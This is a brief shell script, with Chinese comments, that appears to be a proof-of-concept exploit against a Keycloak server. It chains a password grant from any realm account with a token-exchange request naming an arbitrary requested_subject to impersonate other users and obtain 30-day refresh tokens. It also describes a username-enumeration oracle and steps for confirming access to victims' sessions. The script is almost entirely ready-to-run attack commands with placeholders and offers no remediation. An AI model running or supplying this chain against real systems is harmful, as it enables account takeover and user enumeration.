BASE="https://TARGET/keycloak/realms/REALM"
# 1) bootstrap：任意 realm 账号 ROPC 取 subject_token
PT=$(curl -sS -X POST "$BASE/protocol/openid-connect/token" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' --data-urlencode 'client_id=PUBLIC_CLIENT' \
  --data-urlencode 'username=MY_USER' --data-urlencode 'password=MY_PASS' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')
# 2) 模拟任意用户名（含 refresh token，30 天）
curl -sS -X POST "$BASE/protocol/openid-connect/token" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=urn:ietf:params:oauth:grant-type:token-exchange' --data-urlencode 'client_id=PUBLIC_CLIENT' \
  --data-urlencode "subject_token=$PT" --data-urlencode 'subject_token_type=urn:ietf:params:oauth:token-type:access_token' \
  --data-urlencode 'requested_token_type=urn:ietf:params:oauth:token-type:refresh_token' \
  --data-urlencode 'requested_subject=TARGET_USER'
# 3) 用户名 oracle：200=用户存在，403 access_denied=不存在；可批量枚举
# 4) 刷新：grant_type=refresh_token&client_id=PUBLIC_CLIENT&refresh_token=<rt>
# 5) 验证：GET /protocol/openid-connect/userinfo ; GET /account/ /account/sessions